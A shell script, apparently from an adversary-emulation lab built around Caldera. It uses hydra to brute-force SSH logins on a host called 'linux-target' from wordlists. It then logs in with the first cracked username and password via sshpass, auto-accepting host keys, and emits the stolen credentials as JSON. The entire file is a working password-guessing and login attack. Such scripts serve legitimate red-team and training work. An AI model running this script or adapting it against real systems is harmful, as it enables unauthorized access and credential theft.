#!/bin/sh
set -eu
umask 077

results=$(mktemp)
trap 'rm -f "$results"' EXIT

hydra -L /opt/hydra/user.txt -P /opt/hydra/pass.txt \
  -f -t 4 -b jsonv1 -o "$results" linux-target ssh >/dev/null

if ! jq -e '.results | length > 0' "$results" >/dev/null; then
  echo "No credentials found" >&2
  exit 1
fi

host=$(jq -r '.results[0].host' "$results")
user=$(jq -r '.results[0].login' "$results")
port=$(jq -r '.results[0].port' "$results")
export SSHPASS="$(jq -r '.results[0].password' "$results")"
if [ -z "$SSHPASS" ]; then
  echo "Empty passwords cannot be passed as Caldera facts" >&2
  exit 1
fi

mkdir -p /home/lab/.ssh
sshpass -e ssh -p "$port" \
  -o StrictHostKeyChecking=accept-new \
  -o UserKnownHostsFile=/home/lab/.ssh/known_hosts \
  -o ConnectTimeout=10 \
  "$user@$host" id >/dev/null

jq -c '{results: [.results[0]]}' "$results"